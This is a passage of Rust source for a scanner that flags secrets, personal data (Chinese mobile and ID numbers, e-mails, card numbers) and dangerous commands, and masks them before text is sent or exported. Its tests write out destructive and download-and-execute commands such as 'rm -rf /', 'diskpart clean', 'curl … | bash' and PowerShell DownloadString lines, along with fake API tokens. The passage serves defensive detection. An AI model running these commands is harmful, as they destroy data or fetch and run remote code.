        .position(|&b| b == b'\n' || b == b'\r')
        .map(|rel| start + rel)
        .unwrap_or(lower.len());
    let window_end = (start + 160).min(line_end);
    let recurse = find_word_from(lower, b"-recurse", start + 11, window_end)?;
    let force = find_word_from(lower, b"-force", start + 11, window_end)?;
    let recurse_end = recurse + b"-recurse".len();
    let force_end = force + b"-force".len();
    Some(recurse_end.max(force_end))
}

fn scan_disk_format(lower: &[u8], out: &mut Vec<Candidate>) {
    let mut i = 0;
    while i < lower.len() {
        let mut end: Option<usize> = None;
        if word_at(lower, i, b"format-volume") {
            end = Some(i + b"format-volume".len());
        } else if word_at(lower, i, b"format") {
            // `format C:` or `format D: /q`.
            let p = skip_spaces(lower, i + 6);
            if p + 2 <= lower.len()
                && p > i + 6
                && lower[p].is_ascii_alphabetic()
                && lower[p + 1] == b':'
            {
                end = Some(p + 2);
            }
        } else if word_at(lower, i, b"mkfs") {
            let mut q = i + 4;
            while q < lower.len() && (lower[q].is_ascii_alphanumeric() || lower[q] == b'.') {
                q += 1;
            }
            end = Some(q);
        } else if word_at(lower, i, b"diskpart") {
            // `diskpart` followed by `clean` on the same line.
            let line_end = lower[i..]
                .iter()
                .position(|&b| b == b'\n' || b == b'\r')
                .map(|rel| i + rel)
                .unwrap_or(lower.len());
            let window_end = (i + 200).min(line_end);
            if let Some(clean) = find_word_from(lower, b"clean", i + 8, window_end) {
                end = Some(clean + 5);
            }
        }
        if let Some(end) = end {
            out.push(Candidate::new(
                RuleId::DiskFormat,
                i,
                end,
                FORMAT_ADVICE_MASK.to_string(),
            ));
            i = end;
            continue;
        }
        i += 1;
    }
}

fn scan_download_execute(lower: &[u8], out: &mut Vec<Candidate>) {
    let mut line_start = 0;
    while line_start < lower.len() {
        let line_end = lower[line_start..]
            .iter()
            .position(|&b| b == b'\n')
            .map(|rel| line_start + rel)
            .unwrap_or(lower.len());
        if line_end > line_start {
            if let Some((start, end)) = download_execute_in_line(&lower[line_start..line_end]) {
                out.push(Candidate::new(
                    RuleId::DownloadExecute,
                    line_start + start,
                    line_start + end,
                    DOWNLOAD_ADVICE_MASK.to_string(),
                ));
            }
        }
        if line_end >= lower.len() {
            break;
        }
        line_start = line_end + 1;
    }
}

const DOWNLOAD_KEYWORDS: [&[u8]; 4] = [
    b"downloadstring",
    b"downloadfile",
    b"invoke-webrequest",
    b"net.webclient",
];

const SHELL_INTERPRETERS: [&[u8]; 9] = [
    b"bash",
    b"sh",
    b"zsh",
    b"dash",
    b"python",
    b"python3",
    b"iex",
    b"powershell",
    b"pwsh",
];

fn download_execute_in_line(line: &[u8]) -> Option<(usize, usize)> {
    let mut best: Option<(usize, usize)> = None;
    let mut consider = |start: usize, end: usize| {
        if best.map_or(true, |(best_start, _)| start < best_start) {
            best = Some((start, end));
        }
    };

    // PowerShell / IEX reaching a download primitive.
    for shell in [&b"powershell"[..], &b"pwsh"[..]] {
        if let Some(p) = find_word_from(line, shell, 0, line.len()) {
            let limit = (p + shell.len() + 240).min(line.len());
            if let Some(end) = download_keyword_end(line, p + shell.len(), limit) {
                consider(p, end);
            }
        }
    }
    for iex in [&b"iex"[..], &b"invoke-expression"[..]] {
        let mut from = 0;
        while from < line.len() {
            let Some(p) = find_word_from(line, iex, from, line.len()) else {
                break;
            };
            let limit = (p + iex.len() + 160).min(line.len());
            if let Some(end) = download_keyword_end(line, p + iex.len(), limit) {
                consider(p, end);
            }
            from = p + iex.len();
        }
    }

    // `curl ... | bash`, `wget -qO- ... | sh`.
    for fetcher in [&b"curl"[..], &b"wget"[..]] {
        let mut from = 0;
        while from < line.len() {
            let Some(p) = find_word_from(line, fetcher, from, line.len()) else {
                break;
            };
            let limit = (p + fetcher.len() + 240).min(line.len());
            let pipe = line[p + fetcher.len()..limit]
                .iter()
                .position(|&b| b == b'|')
                .map(|rel| p + fetcher.len() + rel);
            if let Some(pipe) = pipe {
                // `||` is a boolean operator, not a pipe to a shell.
                let piped = pipe + 1 < line.len() && line[pipe + 1] != b'|';
                if piped {
                    let q = skip_spaces(line, pipe + 1);
                    for interpreter in SHELL_INTERPRETERS {
                        if word_at(line, q, interpreter) {
                            consider(p, q + interpreter.len());
                            break;
                        }
                    }
                }
            }
            from = p + fetcher.len();
        }
    }

    // `certutil -urlcache -f <url>`.
    if let Some(p) = find_word_from(line, b"certutil", 0, line.len()) {
        let limit = (p + 8 + 200).min(line.len());
        if let Some(q) = find_word_from(line, b"-urlcache", p + 8, limit) {
            consider(p, q + b"-urlcache".len());
        }
    }

    best
}

fn download_keyword_end(line: &[u8], from: usize, limit: usize) -> Option<usize> {
    let mut end: Option<usize> = None;
    for keyword in DOWNLOAD_KEYWORDS {
        if let Some(q) = find_word_from(line, keyword, from, limit) {
            let keyword_end = q + keyword.len();
            end = Some(end.map_or(keyword_end, |current: usize| current.max(keyword_end)));
        }
    }
    end
}

// ---------------------------------------------------------------------
// Privacy shapes.
// ---------------------------------------------------------------------

fn scan_mobiles(buf: &[u8], scanned: &str, out: &mut Vec<Candidate>) {
    let mut i = 0;
    while i + 11 <= buf.len() {
        if buf[i] == b'1'
            && boundary_before(buf, i)
            && (b'3'..=b'9').contains(&buf[i + 1])
            && buf[i + 2..i + 11].iter().all(|b| b.is_ascii_digit())
            && boundary_after(buf, i + 11)
        {
            let first = scanned[i..].chars().next().unwrap_or('1');
            let masked = format!("{}***（11 位）", first);
            out.push(Candidate::new(RuleId::Mobile, i, i + 11, masked));
            i += 11;
            continue;
        }
        i += 1;
    }
}

fn scan_resident_ids(buf: &[u8], scanned: &str, out: &mut Vec<Candidate>) {
    let mut i = 0;
    while i + 18 <= buf.len() {
        if (b'1'..=b'8').contains(&buf[i])
            && boundary_before(buf, i)
            && resident_id_valid(&buf[i..i + 18])
            && boundary_after(buf, i + 18)
        {
            let first = scanned[i..].chars().next().unwrap_or('1');
            let masked = format!("{}***（18 位）", first);
            out.push(Candidate::new(RuleId::ResidentId, i, i + 18, masked));
            i += 18;
            continue;
        }
        i += 1;
    }
}

/// 18-digit PRC resident ID: region, birth date and the ISO 7064
/// MOD 11-2 check digit. The check digit keeps 18-digit order numbers
/// from being reported.
fn resident_id_valid(id: &[u8]) -> bool {
    if id.len() != 18 {
        return false;
    }
    if !id[..17].iter().all(|b| b.is_ascii_digit()) {
        return false;
    }
    let check = id[17].to_ascii_uppercase();
    if !(check.is_ascii_digit() || check == b'X') {
        return false;
    }
    // Birth year 19xx or 20xx.
    let year_ok = (id[6] == b'1' && id[7] == b'9') || (id[6] == b'2' && id[7] == b'0');
    if !year_ok {
        return false;
    }
    let month = (id[10] - b'0') * 10 + (id[11] - b'0');
    let day = (id[12] - b'0') * 10 + (id[13] - b'0');
    if !(1..=12).contains(&month) || !(1..=31).contains(&day) {
        return false;
    }
    const WEIGHTS: [u32; 17] = [7, 9, 10, 5, 8, 4, 2, 1, 6, 3, 7, 9, 10, 5, 8, 4, 2];
    const CHECK: &[u8; 11] = b"10X98765432";
    let sum: u32 = id[..17]
        .iter()
        .enumerate()
        .map(|(index, byte)| u32::from(byte - b'0') * WEIGHTS[index])
        .sum();
    check == CHECK[(sum % 11) as usize]
}

fn is_email_local(b: u8) -> bool {
    b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'%' | b'+' | b'-')
}

fn is_email_domain(b: u8) -> bool {
    b.is_ascii_alphanumeric() || matches!(b, b'.' | b'-')
}

fn email_parts_valid(local: &[u8], domain: &[u8]) -> bool {
    if local.is_empty() || local.len() > 64 || domain.is_empty() || domain.len() > 253 {
        return false;
    }
    if local.starts_with(b".") || local.ends_with(b".") || local.windows(2).any(|w| w == b"..") {
        return false;
    }
    if domain.starts_with(b".") || domain.ends_with(b".") || !domain.contains(&b'.') {
        return false;
    }
    let labels: Vec<&[u8]> = domain.split(|&b| b == b'.').collect();
    if labels.iter().any(|label| {
        label.is_empty()
            || label.len() > 63
            || label.starts_with(b"-")
            || label.ends_with(b"-")
            || !label
                .iter()
                .all(|&b| b.is_ascii_alphanumeric() || b == b'-')
    }) {
        return false;
    }
    // The last label must be a letters-only TLD of at least two letters.
    match labels.last() {
        Some(tld) => tld.len() >= 2 && tld.iter().all(|b| b.is_ascii_alphabetic()),
        None => false,
    }
}

fn scan_emails(buf: &[u8], out: &mut Vec<Candidate>) {
    let mut i = 0;
    while i < buf.len() {
        if buf[i] == b'@' {
            let mut start = i;
            while start > 0 && is_email_local(buf[start - 1]) {
                start -= 1;
            }
            let mut end = i + 1;
            while end < buf.len() && is_email_domain(buf[end]) {
                end += 1;
            }
            while end > i + 1 && buf[end - 1] == b'.' {
                end -= 1;
            }
            if start < i && email_parts_valid(&buf[start..i], &buf[i + 1..end]) {
                let first = buf[start] as char;
                let masked = format!("{}***@***", first);
                out.push(Candidate::new(RuleId::Email, start, end, masked));
                i = end;
                continue;
            }
        }
        i += 1;
    }
}

fn luhn_valid(digits: &[u8]) -> bool {
    let mut sum = 0u32;
    let mut double = false;
    for &byte in digits.iter().rev() {
        let mut digit = u32::from(byte - b'0');
        if double {
            digit *= 2;
            if digit > 9 {
                digit -= 9;
            }
        }
        sum += digit;
        double = !double;
    }
    sum % 10 == 0
}

fn scan_bank_cards(buf: &[u8], scanned: &str, out: &mut Vec<Candidate>) {
    let mut i = 0;
    while i < buf.len() {
        if buf[i].is_ascii_digit() && boundary_before(buf, i) {
            let mut end = i;
            while end < buf.len() && buf[end].is_ascii_digit() {
                end += 1;
            }
            let len = end - i;
            if (16..=19).contains(&len) && boundary_after(buf, end) && luhn_valid(&buf[i..end]) {
                let first = scanned[i..].chars().next().unwrap_or('0');
                let masked = format!("{}***（{} 位）", first, len);
                out.push(Candidate::new(RuleId::BankCard, i, end, masked));
            }
            i = end;
            continue;
        }
        i += 1;
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    const SK_KEY: &str = "sk-proj-AbCdEf1234567890GhIjKlMnOpQrStUvWx";
    const GITHUB_TOKEN: &str = "ghp_A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8";
    const AWS_KEY: &str = "AKIAIOSFODNN7EXAMPLE";
    const SLACK_TOKEN: &str = "xoxb-123456789012-abcdefghijkl";
    const GOOGLE_KEY: &str = "AIzaSyA1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6";
    const JWT: &str = "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.c2lnbmF0dXJlLXRlc3Q";

    fn only_hint(text: &str) -> ContentHint {
        let report = scan(text);
        assert_eq!(
            report.hints.len(),
            1,
            "expected exactly one hint in {text:?}, got {:?}",
            report.hints
        );
        report.hints[0].clone()
    }

    #[test]
    fn empty_text_is_clean() {
        let report = scan("");
        assert!(report.is_clean());
        assert_eq!(report.scanned_bytes, 0);
        assert!(!report.truncated);
        assert_eq!(report.summary(), "");
        assert!(report.categories().is_empty());
        // A blank or punctuation-only text is clean too.
        assert!(scan("   \n\t  ").is_clean());
        assert!(scan("……（）——").is_clean());
    }

    #[test]
    fn ordinary_drawing_text_has_no_hints() {
        let texts = [
            "把标题上移 3 毫米，字号改为 24 磅。",
            "会议纪要：本周五下午三点评审设计稿，地点在三楼会议室。",
            "task-runner-configuration and risk-free desk-lamp",
            "sk-short is not a key; neither is sk-",
            "Use a Bearer token in the header; bearer of good news.",
            "api_key=your_api_key_here; password=****; token: none",
            "The password is hidden on the login page.",
            "订单号 20231234567890，流水号 2023123456789012。",
            "联系电话：138 0013 8000（带空格，不匹配连续 11 位）。",
            "rm -rf ./build && rm -rf target",
            "请按 Format 菜单里的字体设置调整；format: 标题。",
            "curl https://example.com/file.txt -o file.txt",
            "diskpart 是 Windows 自带的磁盘工具。",
            "身份证号 11010519491231002 少了一位校验位。",
            "学习资料第 12 页，坐标系 x=3，y=4。",
        ];
        for text in texts {
            let report = scan(text);
            assert!(
                report.is_clean(),
                "unexpected hints in {text:?}: {:?}",
                report.hints
            );
        }
    }

    #[test]
    fn api_key_prefix_is_detected_and_never_echoed() {
        let text = format!("请检查配置：{SK_KEY} 然后删除。");
        let hint = only_hint(&text);
        assert_eq!(hint.rule, RuleId::ApiKeyPrefix);
        assert_eq!(hint.category, HintCategory::Secret);
        assert_eq!(&text[hint.start..hint.end], SK_KEY);
        assert_eq!(hint.range(), hint.start..hint.end);
        assert_eq!(hint.masked, format!("sk-***（{} 字符）", SK_KEY.len()));
        assert!(!hint.masked.contains("AbCdEf1234567890"));
        assert!(!hint.masked.contains(SK_KEY));
        assert!(!hint.advice.is_empty());
        assert!(!format!("{:?}", hint).contains(SK_KEY));
    }

    #[test]
    fn cloud_token_prefixes_are_detected() {
        let github_pat = "github_pat_11ABCDEFG0123456789_abcdefghijklmnop";
        let samples = [
            (AWS_KEY, "AKIA"),
            (GITHUB_TOKEN, "ghp_"),
            (github_pat, "github_pat_"),
            (SLACK_TOKEN, "xoxb-"),
            (GOOGLE_KEY, "AIza"),
        ];
        for (token, label) in samples {
            let text = format!("令牌：{token}。");
            let hint = only_hint(&text);
            assert_eq!(hint.rule, RuleId::CloudTokenPrefix, "for {token}");
            assert_eq!(hint.category, HintCategory::Secret);
            assert_eq!(&text[hint.start..hint.end], token);
            assert_eq!(hint.masked, format!("{}***（{} 字符）", label, token.len()));
            assert!(!hint.masked.contains(token));
        }
        // Near misses stay quiet: wrong length, lowercase AWS, embedded.
        for text in [
            "AKIAIOSFODNN7EXAMPLEX", // 21 chars, not an access key id
            "akiaiosfodnn7example",  // AWS ids are upper case
            "xghp_A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8",
            "ghp_short",
            "xoxb-12345",
            "AIzaShortKey12345678",
        ] {
            assert!(scan(text).is_clean(), "unexpected hint in {text:?}");
        }
    }

    #[test]
    fn bearer_token_is_detected_and_prose_is_not() {
        let text = format!("Authorization: Bearer {JWT}.");
        let hint = only_hint(&text);
        assert_eq!(hint.rule, RuleId::BearerToken);
        assert_eq!(hint.category, HintCategory::Secret);
        assert_eq!(&text[hint.start..hint.end], format!("Bearer {JWT}"));
        assert_eq!(hint.masked, format!("Bearer ***（{} 字符）", JWT.len()));
        assert!(!hint.masked.contains(&JWT[..12]));

        for text in [
            "Bearer token",
            "Bearer authentication is required.",
            "The bearer of bad news arrived.",
            "Bearer 1234567890123456", // digits only, no letter
            "Bearer <your-token-here>",
        ] {
            assert!(scan(text).is_clean(), "unexpected hint in {text:?}");
        }
    }

    #[test]
    fn key_value_assignments_are_detected_and_placeholders_skipped() {
        let cases = [
            (
                "配置文件里写着 api_key=AbCd1234EfGh5678，请删除。",
                "api_key=AbCd1234EfGh5678",
                "api_key=***（16 字符）",
            ),
            (
                "password: \"S3cr3t Pass!\" 不要外传",
                "password: \"S3cr3t Pass!\"",
                "password=\"***\"（12 字符）",
            ),
            (
                "token = 9f8e7d6c5b4a",
                "token = 9f8e7d6c5b4a",
                "token=***（12 字符）",
            ),
            (
                "client_secret='a1b2c3d4e5f6'",
                "client_secret='a1b2c3d4e5f6'",
                "client_secret=\"***\"（12 字符）",
            ),
            ("pwd=ab12", "pwd=ab12", "pwd=***（4 字符）"),
        ];
        for (text, raw, masked) in cases {
            let hint = only_hint(text);
            assert_eq!(hint.rule, RuleId::KeyValueAssignment, "for {text}");
            assert_eq!(hint.category, HintCategory::Secret);
            assert_eq!(&text[hint.start..hint.end], raw, "for {text}");
            assert_eq!(hint.masked, masked, "for {text}");
        }

        // An environment variable name may carry the key after `_`; the
        // assignment hint wins over the overlapping `sk-` hint.
        let text = format!("OPENAI_API_KEY={SK_KEY}");
        let report = scan(&text);
        assert_eq!(report.hints.len(), 1);
        assert_eq!(report.hints[0].rule, RuleId::KeyValueAssignment);
        assert_eq!(
            &text[report.hints[0].start..report.hints[0].end],
            format!("API_KEY={SK_KEY}")
        );
        assert_eq!(
            report.hints[0].masked,
            format!("api_key=***（{} 字符）", SK_KEY.len())
        );

        for text in [
            "api_key=your_api_key_here",
            "api_key=example_value_123",
            "password=****",
            "password=changeme",
            "token: none",
            "secret_key=${{ secrets.KEY }}",
            "api_key == AbCd1234EfGh5678",
            "tokenizer=AbCd1234EfGh5678",
            "mytoken=AbCd1234EfGh5678",
            "api_key=",
            "pwd=ab1",
        ] {
            assert!(scan(text).is_clean(), "unexpected hint in {text:?}");
        }
    }

    #[test]
    fn dangerous_command_forms_are_detected_as_hints_only() {
        let cases: [(&str, RuleId, &str); 13] = [
            ("rm -rf /", RuleId::RecursiveDelete, "rm -rf /"),
            ("sudo rm -fr ~", RuleId::RecursiveDelete, "rm -fr ~"),
            ("rm -r -f $HOME", RuleId::RecursiveDelete, "rm -r -f $HOME"),
            ("rm --recursive --force /*", RuleId::RecursiveDelete, "rm --recursive --force /*"),
            ("del /s /q C:\\temp", RuleId::RecursiveDelete, "del /s /q"),
            ("rd /s /q D:\\data", RuleId::RecursiveDelete, "rd /s /q"),
            ("rmdir /s /q D:\\data", RuleId::RecursiveDelete, "rmdir /s /q"),
            (
                "Remove-Item -Recurse -Force C:\\work",
                RuleId::RecursiveDelete,
                "Remove-Item -Recurse -Force",
            ),
            ("format C: /q", RuleId::DiskFormat, "format C:"),
            ("mkfs.ext4 /dev/sda1", RuleId::DiskFormat, "mkfs.ext4"),
            ("diskpart clean", RuleId::DiskFormat, "diskpart clean"),
            ("Format-Volume -DriveLetter D", RuleId::DiskFormat, "Format-Volume"),
            (
                "powershell -Command \"IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a.ps1')\"",
                RuleId::DownloadExecute,
                "powershell -Command \"IEX (New-Object Net.WebClient).DownloadString",
            ),
        ];
        for (text, rule, raw) in cases {
            let hint = only_hint(text);
            assert_eq!(hint.rule, rule, "for {text}");
            assert_eq!(hint.category, HintCategory::DangerousCommand);
            assert_eq!(&text[hint.start..hint.end], raw, "for {text}");
            assert!(
                !format!("{:?}", hint).contains(text),
                "raw command echoed for {text}"
            );
            assert!(!hint.masked.contains("http://"));
            assert!(
                hint.advice.contains("不会执行"),
                "advice must say it never runs"
            );
        }

        let download_cases: [(&str, &str); 4] = [
            (
                "iex (New-Object Net.WebClient).DownloadString('http://example.invalid/x')",
                "iex (New-Object Net.WebClient).DownloadString",
            ),
            (
                "curl http://example.invalid/install.sh | bash",
                "curl http://example.invalid/install.sh | bash",
            ),
            (
                "wget -qO- http://example.invalid/x | sh",
                "wget -qO- http://example.invalid/x | sh",
            ),
            (
                "certutil -urlcache -f http://example.invalid/x.exe x.exe",
                "certutil -urlcache",
            ),
        ];
        for (text, raw) in download_cases {
            let hint = only_hint(text);
            assert_eq!(hint.rule, RuleId::DownloadExecute, "for {text}");
            assert_eq!(&text[hint.start..hint.end], raw, "for {text}");
            assert!(!format!("{:?}", hint).contains(raw));
        }

        // Command names without their dangerous shape stay quiet.
        for text in [
            "rm -rf ./build",
            "rm -rf",
            "rm file.txt",
            "del file.txt",
            "rd D:\\empty",
            "Remove-Item notes.md",
            "format: 标题",
            "platform C: is not a format command",
            "curl http://example.invalid/data.json -o data.json",
            "curl http://example.invalid/data.json | jq .",
            "wget http://example.invalid/data.json",
            "certutil -hashfile file.bin SHA256",
            "diskpart list disk",
        ] {
            assert!(scan(text).is_clean(), "unexpected hint in {text:?}");
        }
    }

    #[test]
    fn privacy_shapes_are_detected_and_masked() {
        let mobile = "联系电话：13800138000，工作日接听。";
        let hint = only_hint(mobile);
        assert_eq!(hint.rule, RuleId::Mobile);
        assert_eq!(hint.category, HintCategory::Privacy);
        assert_eq!(&mobile[hint.start..hint.end], "13800138000");
        assert_eq!(hint.masked, "1***（11 位）");

        let id_text = "身份证号 11010519491231002X 已核对。";
        let hint = only_hint(id_text);
        assert_eq!(hint.rule, RuleId::ResidentId);
        assert_eq!(hint.category, HintCategory::Privacy);
        assert_eq!(&id_text[hint.start..hint.end], "11010519491231002X");
        assert_eq!(hint.masked, "1***（18 位）");

        let email_text = "邮箱：zhang.san+work@example.com，欢迎来信。";
        let hint = only_hint(email_text);
        assert_eq!(hint.rule, RuleId::Email);
        assert_eq!(hint.category, HintCategory::Privacy);
        assert_eq!(
            &email_text[hint.start..hint.end],
            "zhang.san+work@example.com"
        );
        assert_eq!(hint.masked, "z***@***");
        assert!(!hint.masked.contains("zhang.san"));
        assert!(!hint.masked.contains("example.com"));

        let card_text = "卡号 4111111111111111（Luhn 校验通过）。";
        let hint = only_hint(card_text);
        assert_eq!(hint.rule, RuleId::BankCard);
        assert_eq!(hint.category, HintCategory::Privacy);
        assert_eq!(&card_text[hint.start..hint.end], "4111111111111111");
        assert_eq!(hint.masked, "4***（16 位）");

        // A valid ID number yields one hint, not a bank card as well.
        let report = scan("11010519491231002X");
        assert_eq!(report.hints.len(), 1);
        assert_eq!(report.hints[0].rule, RuleId::ResidentId);

        // Near misses.
        for text in [
            "110105194912310021", // wrong check digit
            "11010519491231002",  // only 17 digits
            "11010519991331002X", // month 99
            "4111111111111112",   // fails Luhn
            "411111111111111",    // 15 digits
            "1380013800",         // 10 digits
            "138001380001",       // 12 digits
            "12800138000",        // second digit 2 is not a mobile prefix
            "zhang@@example.com",
            "zhang@example",
            "zhang@example.c",
            "zhang@-example.com",
            "@example.com",
        ] {
            assert!(scan(text).is_clean(), "unexpected hint in {text:?}");
        }
    }

    #[test]
    fn rule_switches_disable_rules_one_by_one_and_by_family() {
        let secret_text = format!("密钥 {SK_KEY} 不要外传");
        let privacy_text = "联系邮箱 someone@example.org";
        let command_text = "rm -rf /";

        let no_email = HintConfig {
            rules: RuleSet::ALL.without(RuleId::Email),
            ..HintConfig::default()
        };
        assert!(no_email.scan(privacy_text).is_clean());
        assert_eq!(no_email.scan(&secret_text).hints.len(), 1);

        let no_privacy = HintConfig {
            rules: RuleSet::ALL.without_category(HintCategory::Privacy),
            ..HintConfig::default()
        };
        assert!(no_privacy.scan(privacy_text).is_clean());
        assert_eq!(no_privacy.scan(&secret_text).hints.len(), 1);
        assert_eq!(no_privacy.scan(command_text).hints.len(), 1);

        let no_secrets = HintConfig {
            rules: RuleSet::ALL.without_category(HintCategory::Secret),
            ..HintConfig::default()
        };
        assert!(no_secrets.scan(&secret_text).is_clean());
        assert_eq!(no_secrets.scan(privacy_text).hints.len(), 1);

        let no_commands = HintConfig {
            rules: RuleSet::ALL.without_category(HintCategory::DangerousCommand),
            ..HintConfig::default()
        };
        assert!(no_commands.scan(command_text).is_clean());

        let off = HintConfig {
            rules: RuleSet::NONE,
            ..HintConfig::default()
        };
        assert!(off.scan(&secret_text).is_clean());
        assert!(off.scan(privacy_text).is_clean());
        assert!(off.scan(command_text).is_clean());

        // Re-enabling a single rule works.
        let only_mobile = RuleSet::NONE.with(RuleId::Mobile);
        let config = HintConfig {
            rules: only_mobile,
            ..HintConfig::default()
        };
        assert_eq!(config.scan("手机 13912345678").hints.len(), 1);
        assert!(config.scan(&secret_text).is_clean());
    }

    #[test]
    fn hints_are_sorted_non_overlapping_and_carry_categories() {
        let text = format!(
            "第一行 {SK_KEY}\n第二行 rm -rf /\n第三行 邮箱 someone@example.org 手机 13912345678"
        );
        let report = scan(&text);
        let rules: Vec<RuleId> = report.hints.iter().map(|hint| hint.rule).collect();
        assert_eq!(
            rules,
            vec![
                RuleId::ApiKeyPrefix,
                RuleId::RecursiveDelete,
                RuleId::Email,
                RuleId::Mobile
            ]
        );
        let mut previous_end = 0;
        for hint in &report.hints {
            assert!(
                hint.start >= previous_end,
                "hints overlap: {:?}",
                report.hints
            );
            assert!(hint.end > hint.start);
            assert!(text.is_char_boundary(hint.start));
            assert!(text.is_char_boundary(hint.end));
            previous_end = hint.end;
        }
        assert_eq!(
            report.categories(),
            vec![
                HintCategory::Secret,
                HintCategory::DangerousCommand,
                HintCategory::Privacy
            ]
        );
        assert_eq!(report.count(HintCategory::Secret), 1);
        assert_eq!(report.count(HintCategory::DangerousCommand), 1);
        assert_eq!(report.count(HintCategory::Privacy), 2);
        let summary = report.summary();
        assert!(summary.contains("密钥/凭据 1 处"));
        assert!(summary.contains("危险指令 1 处"));
        assert!(summary.contains("隐私信息 2 处"));
        assert!(!summary.contains(SK_KEY));
        assert!(!summary.contains("someone@example.org"));
    }

    #[test]
    fn long_text_is_truncated_at_a_character_boundary() {
        // Multibyte text longer than the limit: scanned_bytes stays a
        // valid UTF-8 boundary and nothing panics.
        let chinese = "设".repeat(MAX_SCAN_BYTES);
        let report = scan(&chinese);
        assert!(report.is_clean());
        assert!(report.truncated);
        assert!(report.scanned_bytes <= MAX_SCAN_BYTES);
        assert!(report.scanned_bytes >= MAX_SCAN_BYTES - 3);
        assert!(chinese.is_char_boundary(report.scanned_bytes));

        // A secret after the limit is not scanned.
        let mut text = "a ".repeat(MAX_SCAN_BYTES / 2);
        text.push_str(SK_KEY);
        let report = scan(&text);
        assert!(report.is_clean());
        assert!(report.truncated);
        assert_eq!(report.scanned_bytes, MAX_SCAN_BYTES);

        // A large number of hits is capped.
        let mut many = String::new();
        for _ in 0..(MAX_SCAN_BYTES / 24 + 1) {
            many.push_str("sk-AbCdEf1234567890Aa11 ");
        }
        let report = scan(&many);
        assert_eq!(report.hints.len(), MAX_HINTS);
        assert!(report.truncated);
        assert_eq!(report.scanned_bytes, MAX_SCAN_BYTES);

        // Filler under the limit is not marked truncated.
        let short = "设".repeat(100);
        let report = scan(&short);
        assert!(!report.truncated);
        assert_eq!(report.scanned_bytes, short.len());
    }

    #[test]
    fn masks_never_contain_the_full_match() {
        let samples: [(&str, RuleId); 14] = [
            (SK_KEY, RuleId::ApiKeyPrefix),
            (AWS_KEY, RuleId::CloudTokenPrefix),
            (GITHUB_TOKEN, RuleId::CloudTokenPrefix),
            (SLACK_TOKEN, RuleId::CloudTokenPrefix),
            (GOOGLE_KEY, RuleId::CloudTokenPrefix),
            (
                "Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.c2ln",
                RuleId::BearerToken,
            ),
            ("api_key=AbCd1234EfGh5678", RuleId::KeyValueAssignment),
            ("rm -rf /", RuleId::RecursiveDelete),
            ("format C:", RuleId::DiskFormat),
            (
                "curl http://example.invalid/x | bash",
                RuleId::DownloadExecute,
            ),
            ("13800138000", RuleId::Mobile),
            ("11010519491231002X", RuleId::ResidentId),
            ("zhang.san@example.com", RuleId::Email),
            ("4111111111111111", RuleId::BankCard),
        ];
        for (raw, rule) in samples {
            let text = format!("前 {raw} 后");
            let report = scan(&text);
            assert_eq!(report.hints.len(), 1, "for {raw}");
            let hint = &report.hints[0];
            assert_eq!(hint.rule, rule, "for {raw}");
            assert_eq!(&text[hint.start..hint.end], raw, "for {raw}");
            assert!(
                !hint.masked.contains(raw),
                "mask echoes {raw}: {}",
                hint.masked
            );
            assert!(!format!("{:?}", report).contains(raw), "debug echoes {raw}");
            assert!(!report.summary().contains(raw), "summary echoes {raw}");
        }
    }

    #[test]
    fn confirmation_policy_for_send_and_export() {
        let config = HintConfig::default();
        let text = format!("请把 {SK_KEY} 发给模型，联系人 someone@example.org");

        let send = needs_confirmation(&ConfirmContext::new(ConfirmAction::Send, &text, &config));
        assert!(send.required);
        assert_eq!(send.action, ConfirmAction::Send);
        assert_eq!(
            send.categories,
            vec![HintCategory::Secret, HintCategory::Privacy]
        );
        assert_eq!(send.hints.len(), 2);
        assert!(send.summary.starts_with("发送前需要确认："));
        assert!(send.summary.contains("密钥/凭据 1 处"));
        assert!(send.summary.contains("隐私信息 1 处"));
        assert!(send.summary.contains("共 2 处"));
        assert!(!send.summary.contains(SK_KEY));
        assert!(!send.summary.contains("someone@example.org"));

        let export =
            needs_confirmation(&ConfirmContext::new(ConfirmAction::Export, &text, &config));
        assert!(export.required);
        assert_eq!(export.action, ConfirmAction::Export);
        assert_eq!(
            export.categories,
            vec![HintCategory::Secret, HintCategory::Privacy]
        );
        assert!(export.summary.starts_with("导出前需要确认："));

        // The convenience method on the config agrees with the function.
        assert_eq!(config.needs_confirmation(ConfirmAction::Send, &text), send);

        // Clean text never asks for confirmation.
        let clean = needs_confirmation(&ConfirmContext::new(
            ConfirmAction::Export,
            "把标题上移 3 毫米",
            &config,
        ));
        assert!(!clean.required);
        assert!(clean.categories.is_empty());
        assert!(clean.hints.is_empty());
        assert_eq!(clean.summary, "");
    }

    #[test]
    fn confirmation_masks_narrow_which_categories_ask() {
        let email_only = "联系 someone@example.org";
        let secret_text = format!("密钥 {SK_KEY}");

        // Send asks only for secrets; an e-mail alone goes through.
        let send_secret_only = HintConfig {
            confirm_send: CategoryMask::SECRET,
            ..HintConfig::default()
        };
        let decision = send_secret_only.needs_confirmation(ConfirmAction::Send, email_only);
        assert!(!decision.required);
        assert!(decision.categories.is_empty());
        assert_eq!(decision.summary, "");
        assert_eq!(decision.hints.len(), 1, "hints are still reported");
        assert!(
            send_secret_only
                .needs_confirmation(ConfirmAction::Send, &secret_text)
                .required
        );

        // Export asks for privacy only.
        let export_privacy = HintConfig {
            confirm_export: CategoryMask::PRIVACY,
            ..HintConfig::default()
        };
        assert!(
            export_privacy
                .needs_confirmation(ConfirmAction::Export, email_only)
                .required
        );
        let decision = export_privacy.needs_confirmation(ConfirmAction::Export, &secret_text);
        assert!(!decision.required);
        assert_eq!(decision.hints.len(), 1);

        // NONE never asks; a union of masks asks for both families.
        let never = HintConfig {
            confirm_send: CategoryMask::NONE,
            confirm_export: CategoryMask::NONE,
            ..HintConfig::default()
        };
        assert!(
            !never
                .needs_confirmation(ConfirmAction::Send, &secret_text)
                .required
        );
        assert!(
            !never
                .needs_confirmation(ConfirmAction::Export, email_only)
                .required
        );

        let union = CategoryMask::SECRET | CategoryMask::PRIVACY;
        assert!(union.contains(HintCategory::Secret));
        assert!(union.contains(HintCategory::Privacy));
        assert!(!union.contains(HintCategory::DangerousCommand));

        // A disabled rule produces no hint and therefore no confirmation.
